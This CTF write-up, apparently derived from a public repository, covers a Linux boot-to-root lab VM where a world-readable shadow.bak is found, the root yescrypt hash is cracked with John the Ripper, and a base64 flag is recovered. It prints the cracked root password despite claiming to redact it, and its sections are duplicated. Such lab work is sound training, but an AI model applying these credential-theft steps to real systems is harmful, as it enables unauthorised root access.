# TL Priv Escl #1 — CTF Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9CE6DA593814D88`
> Repository: anousheh-qureshi/secleaf-2026-writeups
> Original path: linux/TL-PRIV-ESC.md
> Source: https://github.com/anousheh-qureshi/secleaf-2026-writeups/blob/8bdbec0f3c0b61d662dda69300d73599116a44f1/linux/TL-PRIV-ESC.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The "TL Priv Escl #1" challenge is a Linux-based boot-to-root challenge featured in the SecLeaf Q4 CTF 2026 competition. Competitors are provided with a Virtual Appliance (.ova) representing a Trace Labs OSINT VM environment and initial low-privileged credentials for the user osint. The objective of the challenge is to: 1. Enumerate the local system as a low-privileged user. 2. Locate an insecurely exposed shadow backup file (shadow.bak) containing the root user's password hash. 3. Crack the password hash using John the Ripper to obtain root credentials. 4. Elevate privileges and bypass decoy flag artifacts. 5. Recover the final flag hidden inside a multi-dot hidden directory (...) in root's home directory.

## Concept

The "TL Priv Escl #1" challenge is a Linux-based boot-to-root challenge featured in the SecLeaf Q4 CTF 2026 competition. Competitors are provided with a Virtual Appliance (.ova) representing a Trace Labs OSINT VM environment and initial low-privileged credentials for the user osint. The objective of the challenge is to: 1. Enumerate the local system as a low-privileged user. 2. Locate an insecurely exposed shadow backup file (shadow.bak) containing the root user's password hash. 3. Crack the password hash using John the Ripper to obtain root credentials. 4. Elevate privileges and bypass decoy flag artifacts. 5. Recover the final flag hidden inside a multi-dot hidden directory (...) in root's home directory.

## Objective

Reproduce the documented solution for TL Priv Escl #1 — CTF Writeup and recover the flag.

## Prerequisites

- The challenge prompt provided distribution links for the virtual machine image: Drive Folder: Google Drive Folder Appliance Image: Copy of SecLeaf-001.ova (Size: ~3.79 GB) Default Credentials: osint / TLosint The OVA file was imported into Oracle VM VirtualBox / VMware Workstation as a Debian 64-bit virtual machine. Once booted, initial access was established via console/SSH as user osint.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3.1 Home Directory Inspection
- 3.2 Sensitive Data Exposure: `shadow.bak
- 4.1 Hash Cracking with John the Ripper
- 4.1 Hash Cracking with John the Ripper (command 2)

## Tools

file, john, openssl

## Phases

### analysis: 3.1 Home Directory Inspection

Listing the contents of /home/osint revealed non-standard files left behind by the challenge author: Two critical artifacts were identified: clue.txt: A pointer text file. shadow.bak: A backup of /etc/shadow containing password hashes. Reading clue.txt:

```bash
osint@tlosint:~$ cat clue.txt
Check Home root maybe -.-
```

**Expected:** osint@tlosint:~$ ls -la
total 124040
drwxr-xr-x 26 osint osint      4096 Oct 12 04:46 .
drwxr-xr-x  3 root  root       4096 Jul 25 22:42 ..
-rw-r--r--  1 osint osint        26 Oct  8 18:56 clue.txt
-rw-r--r--  1 osint osint        98 Oct 10 19:49 shadow.bak
drwxr-xr-x  2 osint osint      4096 Oct 10 19:51 .john

### analysis: 3.2 Sensitive Data Exposure: `shadow.bak`

Inspecting shadow.bak revealed an exposed password hash for root: [!NOTE] Hash Analysis: The $y$ prefix indicates the password was hashed using yescrypt, a modern memory-hard, GPU/ASIC-resistant key derivation function adopted by Debian 11+ and Ubuntu 22.04+.

**Expected:** osint@tlosint:~$ cat shadow.bak
root:$y$j9T$m4ZUNRCO.qnqPL/Hbyg1n.$YAWS6EkcrDwEShrgT8mJcGM9CWLQRf9zl6zvMqQ2vw8:20734:0:99999:7:::

### analysis: 4.1 Hash Cracking with John the Ripper

Because shadow.bak had world-readable file permissions, the hash could be cracked locally using John the Ripper. Inspection of the .john directory revealed that the author had already cracked the hash into john.pot: To crack the hash manually using rockyou.txt: Output: Target Account: root Cracked Password: <REDACTED_SECRET>

```bash
osint@tlosint:~$ cat .john/john.pot
$y$j9T$m4ZUNRCO.qnqPL/Hbyg1n.$YAWS6EkcrDwEShrgT8mJcGM9CWLQRf9zl6zvMqQ2vw8:xNnWo6272k7x
```

**Expected:** Loaded 1 password hash (yescrypt [OpenSSL 3.x])
xNnWo6272k7x     (root)
1g 0:00:00:03 DONE (2026-10-10 19:51) 0.3125g/s ...

### analysis: 4.1 Hash Cracking with John the Ripper (command 2)

Because shadow.bak had world-readable file permissions, the hash could be cracked locally using John the Ripper. Inspection of the .john directory revealed that the author had already cracked the hash into john.pot: To crack the hash manually using rockyou.txt: Output: Target Account: root Cracked Password: <REDACTED_SECRET>

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt shadow.bak
```

**Expected:** Loaded 1 password hash (yescrypt [OpenSSL 3.x])
xNnWo6272k7x     (root)
1g 0:00:00:03 DONE (2026-10-10 19:51) 0.3125g/s ...

### analysis: 4.2 Elevating to Superuser

Switch to the root account using su: Root privileges successfully achieved.

**Expected:** osint@tlosint:~$ su -
Password: <REDACTED_SECRET>
root@tlosint:~# id
uid=0(root) gid=0(root) groups=0(root)

### flag_recovery: 5. Flag Hunting & Decoy Analysis

Navigating to /root:

**Expected:** root@tlosint:~# ls -la /root
total 44
drwx------  9 root root 4096 Oct 10 19:53 .
drwxr-xr-x 18 root root 4096 Jul 25 22:42 ..
drwxr-xr-x  2 root root 4096 Oct  8 18:19 flag
drwxr-xr-x  3 root root 4096 Oct  8 18:27 osint
drwxr-xr-x  3 root root 4096 Oct  8 19:01 root
drwxr-xr-x  2 root root 4096 Oct 10 19:43 shadow

### flag_recovery: 5.2 Locating the True Flag

A recursive search inside /root/root uncovered a hidden directory named ... (three dots): Reading and decoding the contents of /root/root/.../flag.txt: Wrapping in the required format SecLeaf{} gives the final flag: Final Flag: <REDACTED_FLAG>

```bash
root@tlosint:~# cat /root/root/.../flag.txt
bG9jYWxfZXNjbDR0M19yMDB0

root@tlosint:~# echo 'bG9jYWxfZXNjbDR0M19yMDB0' | base64 -d
local_escl4t3_r00t
```

**Expected:** root@tlosint:~# ls -la /root/root/
total 12
drwxr-xr-x 3 root root 4096 Oct  8 19:01 .
drwx------ 9 root root 4096 Oct 10 19:53 ..
drwxr-xr-x 2 root root 4096 Oct  8 19:02 ...
-rw-r--r-- 1 root root   56 Oct  8 18:59 root.txt

root@tlosint:~# ls -la /root/root/.../
total 12
drwxr-xr-x 2 root root 4096 Oct  8 19:02 .
drwxr-xr-x 3 root root 4096 Oct  8 19:01 ..
-rw-r--r-- 1 root root   25 Oct  8 19:04 flag.txt

## Source

- Repository: `anousheh-qureshi/secleaf-2026-writeups`
- Path: `linux/TL-PRIV-ESC.md`
- Commit: `8bdbec0f3c0b61d662dda69300d73599116a44f1`
- URL: https://github.com/anousheh-qureshi/secleaf-2026-writeups/blob/8bdbec0f3c0b61d662dda69300d73599116a44f1/linux/TL-PRIV-ESC.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
